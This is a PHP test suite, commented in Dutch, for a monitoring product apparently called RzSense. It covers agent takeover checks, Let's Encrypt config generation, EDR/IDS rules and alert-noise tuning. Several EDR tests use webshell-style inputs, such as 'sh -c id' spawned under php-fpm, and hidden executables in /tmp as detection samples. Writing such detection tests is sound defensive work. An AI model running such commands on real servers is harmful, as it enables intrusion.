$tkCmp = array_column(AgentShadow::compare(['patch' => ['mgr' => 'rpm', 'avail' => 2, 'sec' => 1, 'rb' => 0, 'list' => [['tzdata', '2025a', 0], ['openssl', '3.2.2', 1]]]],
    ['patch' => ['mgr' => 'rpm', 'avail' => 2, 'sec' => 1, 'rb' => false, 'list' => [['openssl', '3.2.2', 1, ''], ['tzdata', '2025a', 0, '']]]]), null, 'k');
ok($tkCmp['updates']['ok'], 'proef: dezelfde updates (andere volgorde) zijn gelijk');
$tkCmp = array_column(AgentShadow::compare(['patch' => ['mgr' => 'rpm', 'avail' => 1, 'sec' => 0, 'rb' => 0, 'list' => [['tzdata', '2025a', 0]]]],
    ['patch' => ['mgr' => 'rpm', 'avail' => 2, 'sec' => 1, 'rb' => false, 'list' => [['openssl', '3.2.2', 1, ''], ['tzdata', '2025a', 0, '']]]]), null, 'k');
ok(!$tkCmp['updates']['ok'] && str_contains($tkCmp['updates']['bash'], 'openssl'), 'proef: een update die de Go-agent mist is een verschil: ' . $tkCmp['updates']['bash']);
foreach (['auth_events', 'weblog_swag', 'weblog_ha', 'weblog_vw', 'patch_on', 'ids_enabled', 'vuln_enabled'] as $tkK) {
    save_setting($tkK, '0');
}
save_setting('weblog_swag', '1');
save_setting('ids_enabled', '1');   // logs van webdiensten horen bij het IDS
ok(!in_array('Logs van webdiensten', AgentTakeover::blockers($tkHost()), true) && !in_array('IDS', AgentTakeover::blockers($tkHost()), true), 'logs van webdiensten staan aan, maar deze server heeft er geen: dat is geen blokkade; het IDS zelf ook niet meer (1.360.0): ' . implode(', ', AgentTakeover::blockers($tkHost())));
AgentData::put($tkH, 'shadow', ['at' => now(), 'rounds' => 1, 'rounds_ok' => 1, 'win' => '1']);
AgentShadow::noteBashEdr($tkH, ['audit' => 'ok', 'file' => 'ok', 'ctr' => 'none', 'fam' => 'rhel', 'epel' => 1, 'systemd' => 1, 'yara' => 'missing', 'queue' => 4, 'ysha' => 'x']);
$tkEb = AgentShadow::bashNow($tkH)['edr_obs'] ?? [];
$tkEc = static fn(array $go) => array_column(AgentShadow::compare(['edr_obs' => $go], ['edr_obs' => $tkEb]), 'ok', 'k')['EDR (proef): sensoren'] ?? null;
ok(!isset($tkEb['queue']) && $tkEc(['audit' => 'ok', 'file' => 'ok', 'ctr' => 'none', 'fam' => 'rhel', 'epel' => 1, 'systemd' => 1, 'yara' => 'missing']) === true
    && $tkEc(['audit' => 'locked', 'file' => 'ok', 'ctr' => 'none', 'fam' => 'rhel', 'epel' => 1, 'systemd' => 1, 'yara' => 'missing']) === false,
    'EDR-proef: de stand van de sensoren wordt vergeleken (zonder de wachtrij), en regels die er niet staan zijn een verschil');
ok(!array_intersect(['Realtime', 'Endpoint-sensoren (EDR)'], AgentTakeover::blockers(['realtime' => 1] + $tkHost())), 'Realtime en de endpoint-sensoren houden het overnemen niet meer tegen (1.361.0): ' . implode(', ', AgentTakeover::blockers(['realtime' => 1] + $tkHost())));
AgentShadow::noteBashRansom($tkH, ['on' => 1, 'paths' => [['k' => 'a', 'p' => '/srv/share', 'n' => 3], ['k' => 'b', 'p' => '/home']], 'cand' => [['smb', '/srv/share'], ['home', '/home']]]);
$tkRb = AgentShadow::bashNow($tkH)['ransom_obs'] ?? [];
$tkRc = static fn(array $go) => array_column(AgentShadow::compare(['ransom_obs' => $go], ['ransom_obs' => $tkRb]), 'ok', 'k');
ok($tkRc(['paths' => ['/home', '/srv/share'], 'cand' => ['home /home', 'smb /srv/share']]) === ['Ransomware (proef): bewaakte mappen' => true, 'Ransomware (proef): mappen om uit te kiezen' => true]
    && $tkRc(['paths' => ['/home'], 'cand' => ['home /home', 'smb /srv/share']])['Ransomware (proef): bewaakte mappen'] === false,
    'ransomware-proef: dezelfde bewaakte mappen en dezelfde keuzes zijn gelijk; een map minder is een verschil');
ok(!in_array('Ransomware', array_map('strval', AgentTakeover::blockers($tkHost())), true), 'ransomware-detectie houdt het overnemen niet meer tegen (1.362.0)');
$tkCpu = static fn(array $go) => array_column(AgentShadow::compare($go + ['cpu' => ['pct' => 100, 'cores' => 1, 'load' => [1, 1, 1]]], ['cpu' => ['pct' => 1.5, 'cores' => 1, 'load' => [1, 1, 1]]]), 'ok', 'k')['cpu: gebruik (%)'];
ok($tkCpu([]) === false && $tkCpu(['cpu_disturbed' => 1]) === true, 'proef: een CPU-meting terwijl de bash-agent bezig was telt niet als verschil; zonder die melding wel');
$tkPx = static fn(array $o) => array_column(AgentShadow::compare(['proxy_obs' => $o], []), 'ok', 'k')['Reverse proxy (proef): het beleid dat de Go-agent zou schrijven'] ?? null;
ok($tkPx(['kind' => 'swag', 'sites' => ['a', 'b'], 'hash' => 'abc', 'applied' => 'abc', 'same_http' => true, 'same_srv' => true]) === true
    && $tkPx(['kind' => 'swag', 'sites' => [], 'hash' => 'abc', 'applied' => 'abc', 'same_http' => false, 'same_srv' => true]) === false
    && $tkPx(['kind' => 'swag', 'sites' => [], 'hash' => 'nieuw', 'applied' => 'abc', 'same_http' => false, 'same_srv' => true]) === null
    && $tkPx(['kind' => 'none', 'sites' => [], 'hash' => 'abc']) === null,
    'reverse-proxy-proef: hetzelfde beleid is gelijk, een ander beleid een verschil; een beleid dat de bash-agent nog niet doorvoerde telt niet');
AgentShadow::noteBashApps($tkH, 60);
$tkAc = static fn(int $n) => array_column(AgentShadow::compare(['apps_obs' => ['n' => $n]], ['apps_obs' => AgentShadow::bashNow($tkH)['apps_obs'] ?? []]), 'ok', 'k')["Programma's (proef): draaiende programma's"] ?? null;
ok($tkAc(63) === true && $tkAc(57) === true && $tkAc(75) === false, "Programma's-proef: een paar programma's meer of minder is geen verschil, een kwart meer wel");
AgentData::put($tkH, 'shadow', null);
AgentData::put($tkH, 'edr_obs_bash', null);
AgentData::put($tkH, 'ransom_obs_bash', null);
AgentData::put($tkH, 'apps_obs_bash', null);
$tkFw = static fn(array $fw, array $iso = []) => array_column(AgentShadow::compare(['ids_obs' => ['fimc' => [], 'fw' => $fw, 'iso' => $iso]], ['ids_obs' => ['has2' => true, 'fimc' => []]]), 'ok', 'k');
ok(($tkFw(['build' => true, 'sig' => 'abc', 'bash_sig' => 'abc', 'n' => 3, 'kn' => 1, 'decoy' => '2223'])['IDS (proef): firewall (wat de Go-agent zou zetten)'] ?? null) === true
    && ($tkFw(['build' => true, 'sig' => 'abc', 'bash_sig' => 'xyz', 'n' => 3, 'kn' => 1])['IDS (proef): firewall (wat de Go-agent zou zetten)'] ?? null) === false
    && !isset($tkFw(['build' => true, 'sig' => 'abc', 'bash_sig' => ''])['IDS (proef): firewall (wat de Go-agent zou zetten)'])
    && !isset($tkFw(['build' => false, 'state' => 'unsupported'])['IDS (proef): firewall (wat de Go-agent zou zetten)'])
    && ($tkFw([], ['sig' => 'a', 'bash_sig' => 'b', 'n' => 4])['IDS (proef): isoleren (wat de Go-agent open zou laten)'] ?? null) === false,
    'IDS-proef: de firewall die de Go-agent zou zetten telt alleen mee als de bash-agent er ook een zette, en moet dan dezelfde lijst zijn');
q("INSERT INTO weblog_state (host_id, src, path, seen_at) VALUES (?, 'swag', '/opt/swag/config/log/nginx', ?)", [$tkH, now()]);
ok(!in_array('Logs van webdiensten', AgentTakeover::blockers($tkHost()), true), 'ook met zo\'n log houden logs van webdiensten het overnemen niet meer tegen (1.364.0): ' . json_encode(AgentTakeover::blockers($tkHost()), JSON_UNESCAPED_UNICODE));
q('DELETE FROM weblog_state WHERE host_id = ?', [$tkH]);
save_setting('weblog_swag', '0');
save_setting('ids_enabled', '0');
ok(AgentTakeover::blockers($tkHost()) === [], 'zonder die onderdelen houdt niets het tegen: ' . implode(', ', AgentTakeover::blockers($tkHost())));
q("INSERT INTO checks (host_id, name, type, target, enabled) VALUES (?, 'cpu', 'cpu', '', 1), (?, 'nginx', 'service', 'nginx', 1), (?, 'ha', 'ha', 'backup', 1)", [$tkH, $tkH, $tkH]);
$tkB = AgentTakeover::blockers($tkHost());
ok(count($tkB) === 1 && str_contains($tkB[0], '“ha”'), 'een Home Assistant-check houdt het tegen, een CPU- of service-check niet: ' . implode(', ', $tkB));
q("UPDATE checks SET enabled = 0 WHERE host_id = ? AND type = 'ha'", [$tkH]);
ok(AgentTakeover::blockers($tkHost()) === [], 'een uitgeschakelde check telt niet');
q('UPDATE hosts SET agent_tick = 30 WHERE id = ?', [$tkH]);
ok(count(AgentTakeover::blockers($tkHost())) === 1, 'vaker dan elke minuut rapporteren houdt het tegen');
q('UPDATE hosts SET agent_tick = NULL, realtime = 1 WHERE id = ?', [$tkH]);
ok(AgentTakeover::blockers($tkHost()) === [], 'Realtime houdt het overnemen niet meer tegen (1.361.0: de Go-agent heeft een eigen watcher)');
q('UPDATE hosts SET realtime = 0 WHERE id = ?', [$tkH]);
$tkC = AgentTakeover::check($tkH);
ok(!$tkC['can'] && $tkC['proof'] !== [] && isset(AgentTakeover::request($tkH, true)['error']) && (int) $tkHost()['go_want'] === 0, 'zonder proef kan overnemen niet, en de vraag wordt niet bewaard');
$tkReady = ['systemd' => true, 'bash_timer' => true, 'fallback' => true, 'key_write' => true, 'cache_write' => true, 'mode' => 'shadow', 'note' => ''];
$tkShadow = ['at' => now(), 'since' => now(), 'version' => AGENT_WIN_LATEST, 'rounds' => 59, 'rounds_ok' => 59, 'win' => str_repeat('1', 59), 'same' => 5, 'n' => 5, 'items' => [], 'ready' => $tkReady];
AgentData::put($tkH, 'shadow', $tkShadow);
ok(!AgentTakeover::check($tkH)['can'], '59 proefrondes is nog niet genoeg');
AgentData::put($tkH, 'shadow', ['rounds' => 100, 'rounds_ok' => 97, 'win' => str_repeat('0', 3) . str_repeat('1', 97)] + $tkShadow);
ok(!AgentTakeover::check($tkH)['can'], '97% gelijk is niet genoeg');
AgentData::put($tkH, 'shadow', ['rounds' => 100, 'rounds_ok' => 99, 'win' => str_repeat('0', 1) . str_repeat('1', 99),  'ready' => ['fallback' => false] + $tkReady] + $tkShadow);
$tkC = AgentTakeover::check($tkH);
ok(!$tkC['can'] && count($tkC['need']) === 1 && $tkC['proof'] === [], 'zonder het bewakertje voor de terugval kan het niet');
AgentData::put($tkH, 'shadow', ['rounds' => 100, 'rounds_ok' => 99, 'win' => str_repeat('0', 1) . str_repeat('1', 99),  'version' => '0.0.1'] + $tkShadow);
ok(!AgentTakeover::check($tkH)['can'], 'een verouderde Go-agent neemt niet over');
AgentData::put($tkH, 'shadow', ['rounds' => 100, 'rounds_ok' => 99, 'win' => str_repeat('0', 1) . str_repeat('1', 99),  'at' => date('Y-m-d H:i:s', time() - 900)] + $tkShadow);
ok(!AgentTakeover::check($tkH)['can'], 'zonder verse proefronde kan het niet');
AgentData::put($tkH, 'shadow', ['rounds' => 100, 'rounds_ok' => 99, 'win' => str_repeat('0', 1) . str_repeat('1', 99)] + $tkShadow);
$tkAuto = setting('go_auto', '1');
save_setting('go_auto', '1');
$tkAutoTake = AgentTakeover::shouldTake($tkH);
save_setting('go_auto', '0');
ok(AgentTakeover::check($tkH)['can'] && !AgentTakeover::shouldTake($tkH) && $tkAutoTake, 'na een goede proef kan het; zonder automatisch overstappen vraagt RzSense het pas als jij het vraagt');
save_setting('go_auto', $tkAuto);
$tkR = AgentTakeover::request($tkH, true);
ok(!isset($tkR['error']) && $tkR['want'] && AgentTakeover::shouldTake($tkH), 'gevraagd: RzSense vraagt het bij de volgende proefronde');
q("UPDATE checks SET enabled = 1 WHERE host_id = ? AND type = 'ha'", [$tkH]);
ok(!AgentTakeover::shouldTake($tkH), 'komt er iets bij wat de Go-agent niet kan, dan vraagt RzSense het niet');
// De Go-agent doet het werk (hosts.os = linux-go): terug als er iets bijkomt wat hij niet kan, of als de gebruiker het vraagt
q('UPDATE hosts SET os = ?, agent_version = ?, agent_seen = ? WHERE id = ?', [AgentTakeover::OS, AGENT_WIN_LATEST, now(), $tkH]);
ok(AgentTakeover::check($tkH)['active'] && !AgentTakeover::shouldTake($tkH), 'actief: niet nog eens overnemen');
ok((AgentTakeover::fromAgent(['id' => $tkH, 'name' => 'go-take'], ['ready' => $tkReady, 'arch' => 'amd64', 'agent_version' => AGENT_WIN_LATEST])['go_back'] ?? false) === true, 'er kwam een Home Assistant-check bij: terug naar de bash-agent');
q("UPDATE checks SET enabled = 0 WHERE host_id = ? AND type = 'ha'", [$tkH]);
ok(AgentTakeover::fromAgent(['id' => $tkH, 'name' => 'go-take'], ['ready' => $tkReady, 'arch' => 'amd64', 'agent_version' => AGENT_WIN_LATEST]) === [], 'alles in orde: niets terug te melden');
ok((AgentData::get($tkH, 'goready')['ready']['fallback'] ?? false) === true, 'de stand van de Go-agent is bewaard');
AgentTakeover::request($tkH, false);
ok((AgentTakeover::fromAgent(['id' => $tkH, 'name' => 'go-take'], ['ready' => $tkReady])['go_back'] ?? false) === true && !AgentTakeover::check($tkH)['want'], 'terug gevraagd: de Go-agent krijgt het bij zijn volgende rapport te horen');
$tkClean = AgentTakeover::cleanReady(['systemd' => 1, 'fallback' => 'ja', 'mode' => 'raar', 'note' => str_repeat('x', 900), 'extra' => 'weg']);
ok($tkClean['systemd'] && $tkClean['fallback'] && !$tkClean['key_write'] && $tkClean['mode'] === 'shadow' && mb_strlen($tkClean['note']) === 300 && !isset($tkClean['extra']), 'wat de agent over zichzelf meldt wordt opgeschoond');
q('DELETE FROM checks WHERE host_id = ?', [$tkH]);
q('DELETE FROM hosts WHERE id = ?', [$tkH]);
foreach ($tkOld as $tkK => $tkV) {
    if ($tkV === null) {
        q('DELETE FROM settings WHERE name = ?', [$tkK]);
        unset($GLOBALS['rz_settings']);
    } else {
        save_setting($tkK, (string) $tkV);
    }
}

section("Let's Encrypt (1.358.0)");
ok(LetsEncrypt::validDomain('rzsense.voorbeeld.nl') && LetsEncrypt::validDomain('a-b.c.example.com'), 'gewone domeinnamen zijn goed');
ok(!LetsEncrypt::validDomain('192.168.1.10') && !LetsEncrypt::validDomain('*.voorbeeld.nl') && !LetsEncrypt::validDomain('rzsense')
    && !LetsEncrypt::validDomain('nas.local') && !LetsEncrypt::validDomain('x.lan') && !LetsEncrypt::validDomain('a..b.nl')
    && !LetsEncrypt::validDomain("a.nl\nb") && !LetsEncrypt::validDomain('-a.nl'), 'IP-adressen, wildcards, lokale namen en rare tekens niet');
$leMain = "# RzSense\n<VirtualHost *:80>\n    ServerName rz\n    DocumentRoot /var/www/rzmon/public\n</VirtualHost>\n\n<VirtualHost *:443>\n    ServerName rz\n    ServerAlias 192.168.1.10\n"
    . "    DocumentRoot /var/www/rzmon/public\n    Alias /.well-known/acme-challenge/ /var/lib/rzmon/acme/.well-known/acme-challenge/\n    SSLEngine on\n"
    . "    # Self-signed certificaat van mod_ssl; vervang door Let's Encrypt (zie docs/01-installatie.md)\n    SSLCertificateFile    /etc/pki/tls/certs/localhost.crt\n"
    . "    SSLCertificateKeyFile /etc/pki/tls/private/localhost.key\n    ErrorLog  /var/log/httpd/rzmon_ssl_error.log\n    CustomLog /var/log/httpd/rzmon_ssl_access.log combined\n</VirtualHost>\n";
$leV = (string) LetsEncrypt::apacheVhost($leMain, 'rz.voorbeeld.nl', '/etc/letsencrypt/live/rz.voorbeeld.nl/fullchain.pem', '/etc/letsencrypt/live/rz.voorbeeld.nl/privkey.pem');
ok(str_contains($leV, 'ServerName rz.voorbeeld.nl') && !str_contains($leV, 'ServerAlias') && !str_contains($leV, 'localhost.crt') && !str_contains($leV, '*:80'),
    'Apache: alleen het 443-blok, met het domein en zonder het IP-adres of het eigen certificaat');
ok(str_contains($leV, 'SSLCertificateFile    /etc/letsencrypt/live/rz.voorbeeld.nl/fullchain.pem') && str_contains($leV, 'privkey.pem')
    && str_contains($leV, 'DocumentRoot /var/www/rzmon/public') && str_contains($leV, 'rzmon_le_error.log') && str_contains($leV, 'acme-challenge'),
    'Apache: zelfde regels als rzmon.conf, met het Let\'s Encrypt-certificaat en eigen logbestanden');
ok(LetsEncrypt::apacheVhost("<VirtualHost *:80>\n</VirtualHost>\n", 'rz.voorbeeld.nl', 'c', 'k') === null, 'Apache: zonder 443-blok niets');
ok(basename(LetsEncrypt::APACHE_LE) > basename(LetsEncrypt::APACHE_MAIN), 'Apache: het eigen bestand komt na rzmon.conf (rzmon.conf blijft de standaard op 443, voor de agents op het IP-adres)');
$leN = LetsEncrypt::nginxConf('rz.voorbeeld.nl', 9443, '/c.pem', '/k.pem', false);
ok(str_contains($leN, 'listen 9443 ssl') && !str_contains($leN, '[::]') && str_contains($leN, 'server_name rz.voorbeeld.nl;') && str_contains($leN, 'ssl_certificate     /c.pem;')
    && str_contains($leN, 'include /tmp/rzsense-site.conf;'), 'nginx (container): https op de eigen poort met het certificaat; IPv6 alleen als de host het heeft');
// 1.394.2: de update-test van de Go-agent (/usr/local/bin/.rzsense-new version) is geen verborgen programma; iets anders wel
$rgHid = array_values(array_filter(EdrRules::all(), static fn($r) => $r['id'] === 'rz-hidden-exec'))[0];
ok(!Sigma::match($rgHid, ['Image' => '/usr/local/bin/.rzsense-new', 'CommandLine' => '/usr/local/bin/.rzsense-new version'])
    && Sigma::match($rgHid, ['Image' => '/usr/local/bin/.rzsense-new', 'CommandLine' => '/usr/local/bin/.rzsense-new -c x'])
    && Sigma::match($rgHid, ['Image' => '/tmp/.x', 'CommandLine' => '/tmp/.x version']),
    'EDR: de update-test van de Go-agent is geen verborgen programma, een ander verborgen programma wel');
// 1.398.0: een dienst die systemd start (spiceproxy van Proxmox: perl als www-data) is geen webshell; php-fpm → sh wel
$rgWs = array_values(array_filter(EdrRules::all(), static fn($r) => $r['id'] === 'rz-webshell'))[0];
ok(!Sigma::match($rgWs, ['Image' => '/usr/bin/perl', 'CommandLine' => '/usr/bin/perl -T /usr/bin/spiceproxy start', 'ParentImage' => '/usr/lib/systemd/systemd', 'User' => 'www-data'])
    && !Sigma::match($rgWs, ['Image' => '/usr/bin/perl', 'CommandLine' => '/usr/bin/perl -T /usr/bin/pveproxy start', 'ParentImage' => '', 'User' => 'www-data'])
    && Sigma::match($rgWs, ['Image' => '/usr/bin/dash', 'CommandLine' => 'sh -c id', 'ParentImage' => '/usr/sbin/php-fpm8.2', 'User' => 'www-data'])
    && Sigma::match($rgWs, ['Image' => '/usr/bin/perl', 'CommandLine' => 'perl -e x', 'ParentImage' => '/usr/sbin/nginx', 'User' => 'www-data']),
    'EDR: spiceproxy/pveproxy van systemd is geen webshell, een shell onder php-fpm of nginx wel');
ok(!Sigma::match($rgHid, ['Image' => '/usr/local/bin/.rzsense-check', 'CommandLine' => '/usr/local/bin/.rzsense-check version']), 'EDR: ook de versietest bij met de hand bijwerken is geen verborgen programma');
// 1.398.0: bestandsbewaking: een agent-update met een bestand van deze RzSense is RzSense zelf; een vreemd bestand niet
$oaSh = hash_file('sha256', SM_ROOT . '/agent/rzmon-agent.sh');
ok(Ids::ownAgentFile(['op' => '~', 'x' => ['path' => '/usr/local/bin/rzmon-agent.sh', 'hash' => $oaSh]])
    && !Ids::ownAgentFile(['op' => '~', 'x' => ['path' => '/usr/local/bin/rzmon-agent.sh', 'hash' => str_repeat('a', 64)]])
    && !Ids::ownAgentFile(['op' => '~', 'x' => ['path' => '/etc/passwd', 'hash' => $oaSh]])
    && Ids::ownAgentFile(['op' => '-', 'x' => ['path' => '/usr/local/bin/.rzsense-new.Ez20eS/rzsense.sig']])
    && Ids::ownAgentFile(['op' => '-', 'x' => ['path' => '/usr/local/bin/rzsense-install.Ab12Cd/rzsense']])
    && !Ids::ownAgentFile(['op' => '-', 'x' => ['path' => '/usr/local/bin/rzsense']]),
    'IDS: agent-update met een bestand van RzSense zelf geeft geen melding; een ander bestand of weghalen van de agent wel');
// 1.398.0: een verbinding naar een eigen adres van RzSense is RzSense zelf
$oaIps = Ids::rzmonIps();
ok($oaIps === [] || isset(Edr::rzAddrs()[strtolower($oaIps[0])]), 'EDR: de eigen adressen van RzSense horen bij RzSense zelf');
$oaRu = (string) setting('reserve_url', '');
save_setting('reserve_url', 'https://198.51.100.77:8443/');
ok(isset(Edr::rzAddrs()['198.51.100.77']) && !isset(Edr::rzAddrs()['198.51.100.78']), 'EDR: de andere node (reserve) hoort ook bij RzSense, een ander adres niet');
save_setting('reserve_url', $oaRu);
// 1.399.1: het adres waarmee de Standby zich meldt (zijn URL kan een naam of proxy zijn)
[$oaRole, $oaIp] = [(string) setting('reserve_role', ''), (string) setting('reserve_ip', '')];
save_setting('reserve_role', 'primary');
save_setting('reserve_ip', '192.0.2.204');
$oaPeer = isset(Edr::rzAddrs()['192.0.2.204']);
save_setting('reserve_ip', '127.0.0.1');
$oaLo = isset(Edr::rzAddrs()['127.0.0.1']) === isset(array_fill_keys(Ids::rzmonIps(), true)['127.0.0.1']);
save_setting('reserve_role', $oaRole);
save_setting('reserve_ip', $oaIp);
ok($oaPeer && $oaLo, 'EDR: het adres waarmee de Standby zich meldt hoort bij RzSense (bv. bash → nooddeur van de Standby)');
ok(!isset(Edr::rzAddrs()['203.0.113.77']), 'EDR: een vreemd adres niet');
ok(str_contains(LetsEncrypt::explain("Detail: Timeout during connect (likely firewall problem)", 'rz.nl')[0], 'poort 80')
    && str_contains(LetsEncrypt::explain('urn:ietf:params:acme:error:dns :: NXDOMAIN looking up A', 'rz.nl')[0], 'DNS')
    && str_contains(LetsEncrypt::explain('too many certificates already issued', 'rz.nl')[0], 'te veel'), 'fouten van certbot in gewone taal');

section('Ruiscontrole (1.383.0)');
// Tijdpatroon: 4 dagen rond 03:10 → één cluster; verspreid → niets; over middernacht heen → ook
$nzDay = static fn(int $d, string $hm): int => (int) strtotime(date('Y-m-d', time() - $d * 86400) . " $hm:00");
$nzC = Noise::cluster([[$nzDay(1, '03:10'), 600], [$nzDay(2, '03:05'), 300], [$nzDay(3, '03:20'), 900], [$nzDay(4, '03:12'), 400]]);
ok($nzC !== null && $nzC['times'] === 4 && $nzC['days'] === 4 && $nzC['start'] === '03:00' && $nzC['minutes'] >= 30 && $nzC['minutes'] <= 120, 'tijdpatroon: 4 dagen rond 3:10 → stil venster vanaf 3:00');
ok(Noise::cluster([[$nzDay(1, '01:00'), 60], [$nzDay(2, '09:00'), 60], [$nzDay(3, '15:00'), 60], [$nzDay(4, '21:00'), 60]]) === null, 'tijdpatroon: verspreid over de dag → geen patroon');
ok(Noise::cluster([[$nzDay(1, '03:10'), 60], [$nzDay(1, '03:40'), 60], [$nzDay(1, '03:20'), 60]]) === null, 'tijdpatroon: allemaal op één dag telt niet');
$nzM = Noise::cluster([[$nzDay(1, '23:50'), 300], [$nzDay(2, '00:05'), 300], [$nzDay(3, '23:55'), 300]]);
ok($nzM !== null && $nzM['start'] === '23:45', 'tijdpatroon over middernacht heen');
ok(Noise::key('sys', 'Titel', 'Om 03:10 waren er 5 fouten') === Noise::key('sys', 'Titel', 'Om 04:22 waren er 17 fouten')
    && Noise::key('sys', 'Titel', 'a') !== Noise::key('sys', 'Ander', 'a'), 'sleutel voor dempen: getallen tellen niet mee, de titel wel');

$nzOld = [];
foreach (['self_tune', 'noise_auto', 'value_auto', 'smart_auto', 'noise_trial_until', 'noise2_trial_until', 'advice_day', 'noise_short_min', 'notify_damp_min'] as $nzK) {
    $nzOld[$nzK] = setting($nzK, '');
}
foreach (['self_tune' => '1', 'noise_auto' => '1', 'value_auto' => '1', 'smart_auto' => '1', 'noise_short_min' => '15', 'notify_damp_min' => '15',
    'noise_trial_until' => (string) (time() - 10), 'noise2_trial_until' => (string) (time() + 86400)] as $nzK => $nzV) {
    save_setting($nzK, $nzV);
}
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('nz-unit', '192.0.2.31', 'remote', 1)");
$nzH = (int) db()->lastInsertId();
$nzMk = static function (string $type, string $name, ?float $w = null, ?float $c = null) use ($nzH): int {
    q("INSERT INTO checks (host_id, type, name, target, interval_sec, enabled, notify_fails, thresh_mode, warn_threshold, crit_threshold) VALUES (?, ?, ?, '192.0.2.31', 60, 1, 1, 'manual', ?, ?)",
        [$nzH, $type, $name, $w, $c]);
    return (int) db()->lastInsertId();
};
$nzEp = static function (int $id, int $t, int $dur, int $st = 2): void {
    q('INSERT INTO status_changes (check_id, from_status, to_status, message, created_at) VALUES (?, 0, ?, ?, ?)', [$id, $st, 'x', date('Y-m-d H:i:s', $t)]);
    q('INSERT INTO status_changes (check_id, from_status, to_status, message, created_at) VALUES (?, ?, 0, ?, ?)', [$id, $st, 'x', date('Y-m-d H:i:s', $t + $dur)]);
    q("INSERT INTO alerts (check_id, status, title, message, sent_ok, created_at) VALUES (?, ?, 'x', 'x', 1, ?)", [$id, $st, date('Y-m-d H:i:s', $t)]);
};
// 1. ruimer dempen: 5 van de 6 storingen duurden 10 minuten (vroeger: alles binnen 5 minuten)
$nzWide = $nzMk('ping', 'nz-wijd');
foreach ([1, 2, 3, 4, 5] as $i) {
    $nzEp($nzWide, time() - $i * 21000, 600);
}
$nzEp($nzWide, time() - 6 * 21000, 7200);
// 2. rond hetzelfde tijdstip, geen meetwaarde (ping-storing): stil venster
$nzWin = $nzMk('ping', 'nz-venster');
foreach ([1, 2, 3, 4] as $i) {
    $nzEp($nzWin, $nzDay($i, '02:40'), 420);
}
// 3. rond hetzelfde tijdstip, een meetwaarde (cpu, handmatig): slim met vangnet
$nzSm = $nzMk('cpu', 'nz-slim', 80, 95);
foreach ([1, 2, 3, 4] as $i) {
    $nzEp($nzSm, $nzDay($i, '04:05'), 300, 1);
}
// 4. net boven een vaste drempel, verspreid over de dag: warning iets hoger
$nzVal = $nzMk('cpu', 'nz-waarde', 80, 95);
foreach ([[1, '01:00', 82], [2, '09:00', 83], [3, '15:00', 81], [4, '21:00', 84]] as [$d, $hm, $v]) {
    $t = $nzDay($d, $hm);
    $nzEp($nzVal, $t, 180, 1);
    q('INSERT INTO results (check_id, status, value, created_at) VALUES (?, 1, ?, ?), (?, 1, ?, ?), (?, 0, 50, ?)',
        [$nzVal, $v - 1, date('Y-m-d H:i:s', $t), $nzVal, $v, date('Y-m-d H:i:s', $t + 60), $nzVal, date('Y-m-d H:i:s', $t + 180)]);
}
$nzEps = Advice::episodes(7);
$nzN = array_values(array_filter(SelfTune::noise($nzEps), static fn($p) => $p[1] === $nzWide));
ok($nzN && $nzN[0][3]['wide'] === true && $nzN[0][3]['n'] === 11 && $nzN[0][3]['short'] === 5 && $nzN[0][3]['lim'] === 15,
    'ruimer dempen: 5 van de 6 binnen 15 minuten is genoeg; melden na 11 (storingen van 10 minuten)');
$nzP = [];
foreach (Noise::proposals($nzEps) as $p) {
    $nzP[$p[1]] = $p;
}
ok(($nzP[$nzWin][0] ?? '') === 'twin' && $nzP[$nzWin][3]['start'] === '02:35', 'zelfde moment, geen meetwaarde: voorstel stil venster vanaf 2:35');
ok(($nzP[$nzSm][0] ?? '') === 'tsmart', 'zelfde moment, een meetwaarde: voorstel slim met vangnet');
ok(($nzP[$nzVal][0] ?? '') === 'value' && abs($nzP[$nzVal][3]['to'] - 86.0) < 0.001 && $nzP[$nzVal][3]['near'] === 4, 'net boven de drempel: warning van 80 naar 86 (critical 95 blijft)');
ok(!isset($nzP[$nzWide]), 'kort en willekeurig: geen patroon-voorstel (dat blijft melden na N)');
q('INSERT INTO results (check_id, status, value, created_at) VALUES (?, 2, 97, ?)', [$nzVal, date('Y-m-d H:i:s', time() - 3600)]);
q('INSERT INTO results (check_id, status, value, created_at) VALUES (?, 0, 40, ?)', [$nzVal, date('Y-m-d H:i:s', time() - 3500)]);
ok(Noise::valueFor(ChangeLog::checkRow($nzVal) + ['id' => $nzVal]) === null, 'ook echt critical geweest: de drempel blijft');
q('DELETE FROM results WHERE check_id = ? AND value IN (97, 40)', [$nzVal]);

// In de proefweek alleen voorstellen
Advice::cron(true);
$nzOpen = q("SELECT kind, ref_id FROM advice WHERE state = 'open' AND ref_id IN (?, ?, ?, ?)", [$nzWide, $nzWin, $nzSm, $nzVal])->fetchAll(PDO::FETCH_KEY_PAIR);
ok(count(q("SELECT id FROM advice WHERE state = 'open' AND ref_id IN (?, ?, ?, ?)", [$nzWide, $nzWin, $nzSm, $nzVal])->fetchAll()) === 4, 'proefweek: vier voorstellen open, één per check');
ok((int) q('SELECT notify_fails FROM checks WHERE id = ?', [$nzWide])->fetchColumn() === 1 && q("SELECT thresh_mode FROM checks WHERE id = ?", [$nzSm])->fetchColumn() === 'manual'
    && !q("SELECT 1 FROM maint_windows WHERE scope = 'check' AND ref_id = ?", [$nzWin])->fetchColumn(), 'proefweek: nog niets aangepast');
ok(!q("SELECT 1 FROM advice WHERE kind = 'maint' AND ref_id = ? AND state = 'open'", [$nzWin])->fetchColumn(), 'geen dubbel voorstel: het onderhoudsvenster komt niet naast het stille venster');
ok((bool) array_filter(Advice::list(), static fn($a) => $a['kind'] === 'twin' && $a['ref_id'] === $nzWin && str_contains($a['text'], '02:35')), 'het voorstel staat bij Advies, met het tijdstip');

// Na de proefweek: zelf toegepast
save_setting('noise2_trial_until', (string) (time() - 10));
Advice::cron(true);
ok((int) q('SELECT notify_fails FROM checks WHERE id = ?', [$nzWide])->fetchColumn() === 11, 'na de proefweek: ruimer dempen toegepast (melden na 11)');
ok(q('SELECT thresh_mode FROM checks WHERE id = ?', [$nzSm])->fetchColumn() === 'guard', 'na de proefweek: slim met vangnet');
ok(abs((float) q('SELECT warn_threshold FROM checks WHERE id = ?', [$nzVal])->fetchColumn() - 86.0) < 0.001 && abs((float) q('SELECT crit_threshold FROM checks WHERE id = ?', [$nzVal])->fetchColumn() - 95.0) < 0.001,
    'na de proefweek: warning 86, critical nog 95');
$nzW = q("SELECT * FROM maint_windows WHERE scope = 'check' AND ref_id = ?", [$nzWin])->fetch();
ok($nzW && $nzW['start'] === '02:35' && str_starts_with((string) $nzW['reason'], Noise::WIN_MARK), 'na de proefweek: stil venster voor alleen die check');
